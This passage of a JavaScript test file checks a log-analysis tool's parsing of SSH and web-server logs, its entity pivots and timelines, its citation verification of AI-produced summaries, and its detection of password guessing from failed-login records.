  assert.equal(check('::ffff:c000:207 was named (L2).').status,'supported','canonical IPv6 spelling compares the literal address');
  assert.equal(check('Valid address 203.0.113.1 and nonexistent 203.0.113.99 (L1-L2).').status,'partial');
  const invented=checkCitations('203.0.113.77 and madeup@example.invalid (L1).',rows)[0];
  assert.equal(invented.status,'partial');assert.deepEqual(invented.missing,['203.0.113.77','madeup@example.invalid']);
  assert.equal(checkCitations('ip-999 was named (L1).',rows)[0].status,'partial','recognizable invented aliases remain unsupported without a custom pattern');
});

test('AI evidence is Unicode bounded before sending; identifiers beyond the cut or split token do not verify',()=>{
  assert.deepEqual(clipAiText('plain 🐇 sample',2000),{text:'plain 🐇 sample',clipped:false});
  const long='🦋'.repeat(3000), short=clipAiText(long,2000);
  assert.equal(short.clipped,true);assert.equal([...short.text].length,2000);assert.match(short.text,/ \[truncated\]$/);
  const raw='evidence '+'x'.repeat(1976)+' ip-1234567890 post-cut secret-99';
  const sent=clipAiText(raw,2000);
  assert.ok([...sent.text].length<=2000);assert.ok(!sent.text.includes('ip-12345'));assert.ok(!sent.text.includes('secret-99'));
  assert.match(sent.text,/\[truncated\]$/);
  const clipped=checkCitations('Secret-99, ip-1234567890 were present (L1).',[{n:1,text:sent.text}],['ip-1234567890'],/\b(?:ip|user|host|secret)-\d+\b/gi)[0];
  assert.equal(clipped.status,'partial');assert.ok(clipped.missing.includes('ip-1234567890'));assert.ok(clipped.missing.includes('Secret-99'));
  assert.equal(checkCitations('The account truncated was named (L1).',[{n:1,text:sent.text,clipped:true}],['truncated'])[0].status,'partial','synthetic metadata is not evidence for an account');
  assert.equal(checkCitations('The account truncated was named (L1).',[{n:1,text:'account truncated',clipped:false}],['truncated'])[0].status,'supported');
  const context=clipAiText('🔐'.repeat(9000)+' sensitive-marker',8000);
  assert.equal([...context.text].length,8000);assert.doesNotMatch(context.text,/sensitive-marker/);
});


test('relationship links count recorded outcomes and reproduce their exact events', () => {
  const events = [
    {n: 1, src:'203.0.113.42', user:'Admin|A', host:'web-01', category:'auth', outcome:'success'},
    {n: 2, src:'203.0.113.42', user:'Admin|A', host:'web-01', category:'auth', outcome:'failure'},
    {n: 3, src:'203.0.113.42', user:'Admin|A', host:'web-01', category:'auth', outcome:null},
    {n: 4, src:'203.0.113.42', user:'Admin|A', host:'web-01', category:'process'},
    {n: 5, src:'203.0.113.42', user:'admin|a', host:'web-01', category:'auth', outcome:'failure'},
    {n: 6, src:'203.0.113.43', user:'Admin|A', host:'web-010', category:'auth', outcome:'success'},
    {n: 7, src:'2001:db8::1', user:'a|"b', host:'test|host', category:'auth', outcome:null},
    {n: 8, src:'2001:db8::1', user:'a|"b', host:'test|host', category:'other', outcome:'unknown'},
    {n: 9, src:'203.0.113.42', user:'Admin|A', category:'web', outcome:'success'}
  ];
  const entities = names => names.map(key => ({key}));
  const edges = relationshipEdges(events, entities(['203.0.113.42','2001:db8::1']), entities(['Admin|A','a|"b']), entities(['web-01','test|host']));
  assert.equal(edges.length, 4);
  const checks = [
    ['src','203.0.113.42','Admin|A',[1,2,3],[1,1,1]],
    ['user','Admin|A','web-01',[1,2,3,4],[1,1,2]],
    ['src','2001:db8::1','a|"b',[7],[0,0,1]],
    ['user','a|"b','test|host',[7,8],[0,0,2]]
  ];
  for (const [kind,from,to,lines,counts] of checks) {
    const edge = edges.find(x => x.fromKind===kind && x.from===from && x.to===to);
    assert.deepEqual([edge.ok,edge.bad,edge.unknown],counts);
    assert.deepEqual(events.filter(compile(edge.query)).map(e=>e.n),lines);
  }
  assert.deepEqual(relationshipEdges(events,[],[],[]),[]);
});

test('related entity counts rank by exact shared lines without broadening the pair', () => {
  const all = [
    {n:1,src:'203.0.113.42', user:'Admin',host:'web-02', category:'auth'},
    {n:2,src:'203.0.113.42', user:'Admin',host:'web-01', category:'auth'},
    {n:3,src:'203.0.113.42', user:'Admin',host:'web-01', category:'network'},
    {n:4,src:'203.0.113.43', user:'Admin',host:'web-01', category:'auth'},
    {n:5,src:'203.0.113.42', user:'admin',host:'web-01', category:'auth'},
    {n:6,src:'203.0.113.42', host:'web-01'},
    {n:7,src:'2001:db8::1', user:'a|"b',host:'test|host'},
    {n:8,src:'2001:db8::1', user:'a|"b',host:'test|HOST'}
  ];
  assert.deepEqual(entityRelatedGroups(all,'src','203.0.113.42'),[
    {kind:'user',values:[{key:'Admin',count:3},{key:'admin',count:1}]},
    {kind:'host',values:[{key:'web-01',count:4},{key:'web-02',count:1}]}
  ]);
  for (const [kind,key] of [['src','203.0.113.42'],['user','Admin'],['host','web-01'],['src','2001:db8::1'],['user','a|"b']]) {
    for (const group of entityRelatedGroups(all,kind,key)) {
      for (const related of group.values) {
        const matches=all.filter(compile(relatedEntityQuery(kind,key,group.kind,related.key)));
        assert.deepEqual(matches,all.filter(e=>e[kind]===key && e[group.kind]===related.key));
        assert.equal(matches.length,related.count);
      }
    }
  }
  assert.deepEqual(entityRelatedGroups(all,'host','missing'),[]);
});

test('related entity search and pages keep every ranked identity and exact shared count', () => {
  const all = Array.from({length: 65}, (_, i) => ({
    n: i + 1, raw: 'record ' + i, src: '203.0.113.42', user: 'case-' + i, host: 'web-' + i
  }));
  all.push({ ...all[64], n: 66 }, {n: 67, raw: 'other', src: '203.0.113.42', user: 'Case-63', host: 'Web-63'},
    {n: 68, raw: 'other source', src: '203.0.113.43', user: 'case-63', host: 'web-63'});
  const [users, hosts] = entityRelatedGroups(all, 'src', '203.0.113.42');
  assert.equal(users.values.length, 66);
  const first = pageRelatedEntities(users.values), second = pageRelatedEntities(users.values, '', 1), last = pageRelatedEntities(users.values, '', 99);
  assert.equal(first.rows[0].key, 'case-64');
  assert.equal(first.rows[0].count, 2);
  assert.deepEqual([first.rows.length, second.rows.length, last.rows.length], [30, 30, 6]);
  assert.deepEqual([...first.rows, ...second.rows, ...last.rows], users.values);
  assert.equal(last.index, 2);
  assert.equal(pageRelatedEntities(users.values, '', -5).index, 0);
  const search = pageRelatedEntities(users.values, ' CASE-63 ', 2);
  assert.equal(search.index, 0);
  assert.deepEqual(search.rows, [{key:'case-63', count:1}, {key:'Case-63', count:1}]);
  assert.equal(pageRelatedEntities(users.values, 'not found').total, 0);
  assert.deepEqual(pageRelatedEntities(hosts.values, ' web-63 ').rows, [{key:'web-63', count:1}, {key:'Web-63', count:1}]);
  for (const group of [users, hosts]) for (let i = 0; i < pageRelatedEntities(group.values).count; i++) {
    for (const r of pageRelatedEntities(group.values, '', i).rows)
      assert.equal(all.filter(compile(relatedEntityQuery('src', '203.0.113.42', group.kind, r.key))).length, r.count);
  }
  const punctuation = [{key:'A:"B" <x>', count:2}, {key:'A:B', count:1}];
  assert.deepEqual(pageRelatedEntities(punctuation, ' "b" ').rows, [punctuation[0]]);
});

test('entity timeline clock pivots match every row in exactly one clock and identity', () => {
  const t=(time,clock,label)=>({time,clock,label});
  const key='Casey "Ops"';
  const events=[
    {n:1,time:t(100,'abs','UTC')},{n:2,time:t(10,'abs','UTC')},
    {n:3,time:t(50,'local','no zone')},{n:4,time:t(0,'local','no year/zone')},
    {n:5,time:null},{n:6,time:t(25,'unknown','not comparable')},
    {n:7,time:t('100','abs','not numeric')},{n:8,time:t(Infinity,'abs','invalid')}
  ].map(e=>({...e,user:key,raw:''}));
  events.push({n:9,time:t(50,'abs','UTC'),user:key.toLowerCase(),raw:''});
  const exact=events.filter(e=>e.user===key);
  const groups=entityTimeline(exact,4);
  assert.deepEqual(groups.map(g=>[g.id,g.count,g.rows.map(e=>e.n)]),[
    ['abs',2,[2]],['dated-local',1,[3]],['yearless',1,[4]],['untimed',4,[5]]
  ]);
  const newest=entityTimeline(exact,4,true);
  assert.equal(newest[3].rows[0].n,8);
  assert.equal(newest[3].first,null);
  for (const group of groups) {
    const q=compile(entityClockQuery('user',key,group.id)), rows=events.filter(q);
    assert.equal(rows.length,group.count);
    assert.deepEqual(rows,exact.filter(e=>(clockGroup(e.time)||'untimed')===group.id));
    assert.deepEqual(scopedEventEntity(rows,q.terms),{kind:'user',key});
    assert.equal(scopedEventEntity(rows,q.terms,{group:group.id}),null);
    assert.equal(scopedEventEntity(rows,q.terms,null,'finding'),null);
  }
  for (const q of [`user:=="Casey Ops" clock:untimed`,`user:=="Casey Ops" clock:=unknown`,`user:=="Casey Ops" -clock:=untimed`]) {
    assert.equal(scopedEventEntity(exact,compile(q).terms),null);
  }
});

test('unread inspector follows literal matches across pages, separate from raw neighbors', () => {
  const unread=Array.from({length:251},(_,i)=>({n:i*3+1,raw:'unknown marker: Alpha'}));
  unread.splice(12,0,{n:35,raw:'another unread record'});
  assert.deepEqual(unreadMatchNavigation(unread,'ALPHA',748),{position:250,count:251,previous:745,next:751,page:0});
  assert.deepEqual(unreadMatchNavigation(unread,'ALPHA',751),{position:251,count:251,previous:748,next:null,page:1});
  assert.deepEqual(unreadMatchNavigation(unread,'line:751',751),{position:1,count:1,previous:null,next:null,page:0});
  assert.equal(unreadMatchNavigation(unread,'alpha',35),null);
  assert.equal(unreadMatchNavigation(unread,'alpha',750),null);
  assert.equal(unreadMatchNavigation(unread,'missing',1),null);
  assert.equal(unreadMatchNavigation(unread,'',35).position,13);
});

test('Expert event host column uses the whole match set without inventing hosts', () => {
  const rows=Array.from({length:251},(_,i)=>({n:i+1,host:i===250?'web-01':undefined}));
  assert.equal(eventTableHostColumn(rows),true);
  assert.equal(eventTableHostColumn(rows,true),false);
  assert.equal(eventTableHostColumn(rows.slice(0,250)),false);
  assert.equal(eventTableHostColumn([],false),false);
  assert.equal(eventTableHostColumn([{host:null},{host:''},{}]),false);
  assert.equal(eventTableHostColumn(rows.filter(e=>e.host==='web-01')),true);
});

test('event type pivots add exact type without widening text/evidence or duplicating a term', () => {
  const type='Successful login', base='user:=="Casey" "alpha"', q=eventTypePivot(base,type);
  assert.equal(q,base+' type:="Successful login"');
  assert.equal(eventTypePivot(q,type),null);
  assert.equal(eventTypePivot('raw:"incomplete',type),null);
  assert.equal(eventTypePivot('', ''),null);
  const special='label "quoted" '+String.fromCharCode(92)+'value';
  const quoted=eventTypePivot('',special);
  assert.equal(compile(quoted)({type:special,raw:''}),true);
  assert.equal(compile(quoted)({type:special+' extra',raw:''}),false);
  const evs=[
    {n:1,user:'Casey',type,raw:'alpha',time:{time:1000,clock:'abs'}},
    {n:2,user:'Casey',type:'Failed login',raw:'alpha',time:{time:1000,clock:'abs'}},
    {n:3,user:'casey',type,raw:'alpha',time:{time:1000,clock:'abs'}},
    {n:4,user:'Casey',type,raw:'beta',time:{time:1000,clock:'abs'}},
    {n:5,user:'Casey',type,raw:'alpha',time:{time:2000,clock:'abs'}},
    {n:6,user:'Casey',type,raw:'alpha',time:{time:1000,clock:'abs'}},
    {n:7,user:'Casey',type,raw:'alpha',time:{time:1000,clock:'local'}},
  ];
  const range={group:'abs',from:0,to:1500}, finding={evidence:evs.filter(e=>e.n!==6)};
  assert.deepEqual(selectEvents(evs,base,range,finding).rows.map(e=>e.n),[1,2]);
  assert.deepEqual(selectEvents(evs,q,range,finding).rows.map(e=>e.n),[1]);
});

test('an original line labels exactly the parts Signal read', () => {
  const labels = (line, cfg) => lineParts(line, parseLogs(line, cfg).events[0], cfg).filter(p => p.kind).map(p => `${p.label}=${p.text}`);
  assert.deepEqual(labels('Nov 30 08:12:00 web-01 sshd[1090]: Failed password for root from 203.0.113.42 port 42001 ssh2'),
    ['When=Nov 30 08:12:00', 'Computer=web-01', 'Account=root', 'From=203.0.113.42']);
  assert.deepEqual(labels('Nov 30 08:12:00 web-01 sshd[1090]: Failed password for root from 203.0.113.42 port 42001 ssh2', { syslogYear: 2026 })[0], 'When=Nov 30 08:12:00');
  assert.deepEqual(labels('198.51.100.61 - - [30/Nov/2026:07:58:00 +0000] "GET /pricing HTTP/1.1" 404 512 "-" "x"'),
    ['From=198.51.100.61', 'When=30/Nov/2026:07:58:00 +0000', 'Page=/pricing', 'Result=404']);
  assert.ok(!labels('198.51.100.61 - - [30/Nov/2026:07:58:00 +0000] "GET /pricing HTTP/1.1" 404 404 "-" "x"').some(l => l.startsWith('Result')), 'an unclear repeat stays unlabeled');
  assert.deepEqual(labels('2026-11-30T08:12:00Z web-01 sshd[1]: Failed password for sshd from 203.0.113.42 port 1 ssh2').filter(l => l.startsWith('Account')), ['Account=sshd']);
  // The program name is not the account, and part of a longer address is not the source.
  const parts = lineParts('2026-11-30T08:12:00Z web-01 sshd[1]: Failed password for sshd from 10.0.0.1 port 1 ssh2, not 110.0.0.1 or 10.0.0.12', { src: '10.0.0.1', user: 'sshd', fields: {} });
  assert.deepEqual(parts.map(p => p.kind).filter(Boolean), ['user', 'src']);
  assert.match(parts[parts.findIndex(p => p.kind === 'user') - 1].text, /for $/);
});

test('labels never change the text of any example line', () => {
  for (const s of SCENARIOS) for (const e of parseLogs(s.text).events) {
    const parts = lineParts(e.raw, e);
    assert.equal(parts.map(p => p.text).join(''), e.raw);
    assert.ok(parts.every(p => p.text));
  }
  assert.deepEqual(lineParts('<b>unread</b>', undefined), [{ text: '<b>unread</b>' }]);
});

const nginxError = (at, text, src = '203.0.113.9') => `2026/12/04 ${at} [error] 812#812: *44 ${text}, client: ${src}, server: shop.example, request: "GET /admin/ HTTP/1.1", host: "shop.example"`;
const apacheError = (at, text, client = '203.0.113.9:50122') => `[Fri Dec 04 ${at}.123456 2026] [auth_basic:error] [pid 812:tid 139] [client ${client}] ${text}`;

test('web server error logs: wrong passwords and unknown accounts, from Nginx and Apache', () => {
  const see = line => { const e = one(line); return e && [e.parser, e.type, e.src, e.user, e.fields.path, e.fields.invalidUser, e.host]; };
  assert.deepEqual(see(nginxError('09:12:01', 'user "admin": password mismatch')), ['weberror', 'Failed login', '203.0.113.9', 'admin', '/admin/', undefined, undefined]);
  assert.deepEqual(see(nginxError('09:12:01', 'user "bob" was not found in "/etc/nginx/.htpasswd"', '2001:db8::9')), ['weberror', 'Failed login', '2001:db8::9', 'bob', '/admin/', true, undefined]);
  assert.deepEqual(see(apacheError('09:12:01', 'AH01617: user admin: authentication failure for "/admin/": Password Mismatch')), ['weberror', 'Failed login', '203.0.113.9', 'admin', '/admin/', undefined, undefined]);
  assert.deepEqual(see(apacheError('09:12:01', 'AH01618: user bob not found: /admin/, referer: https://shop.example/', '2001:db8::9:50122')), ['weberror', 'Failed login', '2001:db8::9', 'bob', '/admin/', true, undefined]);
  assert.deepEqual(see('[Fri Dec 04 09:12:01 2026] [error] [client 2001:db8::9] user bob not found: /admin/').slice(1, 4), ['Failed login', '2001:db8::9', 'bob'], 'Apache 2.2 has no port');
  assert.deepEqual(see(`Dec  4 09:12:01 web-01 nginx: ${nginxError('09:12:01', 'user "admin": password mismatch')}`).slice(1, 7), ['Failed login', '203.0.113.9', 'admin', '/admin/', undefined, 'web-01']);
  assert.match(describeEvent(one(nginxError('09:12:01', 'user "admin": password mismatch'))), /^Someone from 203\.0\.113\.9 typed a wrong password for \/admin\/ as "admin"\.$/);
  // Anything else is listed, and never counted as a try.
  for (const line of [nginxError('09:12:01', 'open() "/srv/x" failed (2: No such file or directory)'), nginxError('09:12:01', 'no user/password was provided for basic authentication'),
    apacheError('09:12:01', 'AH01630: client denied by server configuration: /srv/x'), '2026/12/04 09:12:01 [notice] 1#1: signal process started']) assert.equal(see(line)[1], 'Other app message', line);
  assert.equal(one('2026/02/30 09:12:01 [error] 812#812: x'), undefined, 'impossible date');
  assert.deepEqual(recognize(nginxError('09:12:01', 'x')), ['Website errors']);
});

test('web server error logs: times keep their honest clock and are labeled', () => {
  for (const [line, ms] of [[nginxError('09:12:01', 'x'), 0], [apacheError('09:12:01', 'x'), 123]]) {
    const e = one(line); assert.equal(clockGroup(e.time), 'dated-local'); assert.equal(e.time.time, Date.UTC(2026, 11, 4, 9, 12, 1, ms));
    const labels = lineParts(line, e).filter(p => p.kind).map(p => p.kind); assert.ok(labels.includes('time') && labels.includes('src'), line);
  }
  const wrapped = one(JSON.stringify({ log: nginxError('09:12:01', 'x') + '\n', stream: 'stderr', time: '2026-12-04T14:12:01.5Z' }));
  assert.deepEqual([wrapped.parser, wrapped.time.clock, wrapped.time.time], ['weberror', 'abs', Date.UTC(2026, 11, 4, 14, 12, 1, 500)]);
});

test('web server error logs: typed text cannot blame another address', () => {
  const faked = one(nginxError('09:12:01', 'user "x": password mismatch, client: 198.51.100.7, server: a": password mismatch'));
  assert.equal(faked.src, undefined);
  assert.equal(one(apacheError('09:12:01', 'AH01618: user [client 198.51.100.7] not found: /admin/')).src, '203.0.113.9');
  assert.notEqual(one('Nov 30 08:12:05 web-01 sshd[9]: Invalid user 2026/12/04 09:12:01 [error] 1#1: user "a": password mismatch, client: 198.51.100.7 from 203.0.113.9 port 5')?.parser, 'weberror');
  const t = performance.now(); parseLogs(nginxError('09:12:01', 'user "' + '": , client: '.repeat(1500))); parseLogs(apacheError('09:12:01', 'user ' + ': authentication failure for "'.repeat(600))); assert.ok(performance.now() - t < 250);
});

test('a web server error log on its own asks for the access log', () => {
  const next = text => { const c = analyze(text); assert.equal(c.unparsed.length, 0); return shortAnswer(c).next[0]; };
  assert.match(next('2026/12/14 02:00:00 [error] 123#0: *5 open() "/x" failed (2: No such file), client: 203.0.113.5'), /access log/);
  assert.match(next('[Mon Dec 14 02:00:00.123456 2026] [core:error] [pid 123] [client 203.0.113.5:1234] File does not exist: /x'), /access log/);
  assert.doesNotMatch(next("2026/12/14 02:00:00 [error] 123#0: *5 x, client: 203.0.113.5\n203.0.113.5 - - [14/Dec/2026:02:00:00 +0000] \"GET / HTTP/1.1\" 200 5"), /access log/);
});

test('web server error logs: guessing is found, a few typos are not, and success is never claimed', () => {
  const tries = (count, text) => Array.from({ length: count }, (_, i) => nginxError(`09:12:${String(i).padStart(2, '0')}`, text ?? `user "admin": password mismatch`));
  assert.deepEqual(ids(analyze(tries(2).join('\n'))), []);
  assert.deepEqual(ids(analyze(tries(30, 'open() "/srv/x" failed (2: No such file or directory)').join('\n'))), []);
  const guessed = analyze(tries(12).join('\n')), answer = shortAnswer(guessed);
  assert.deepEqual(ids(guessed), ['brute-force']); assert.equal(answer.title, 'Password guessing, but no sign it worked');
  assert.match(answer.next[0], /access log for 203\.0\.113\.9.*doesn't record logins that worked/); assert.match(answer.next[1], /fail2ban/);
  // A login to something else from the same address doesn't show this password worked.
  const elsewhere = analyze([...tries(12), '2026-12-04 09:20:00 web-01 sshd[9]: Accepted password for ana from 203.0.113.9 port 5 ssh2', '2026-12-04 09:20:00 mail dovecot: imap-login: Login: user=<ana>, method=PLAIN, rip=203.0.113.9, lip=10.0.0.2'].join('\n'));
  assert.ok(elsewhere.events.filter(e => e.type === 'Successful login').length >= 1); assert.ok(!ids(elsewhere).includes('success-after-fail'));
});
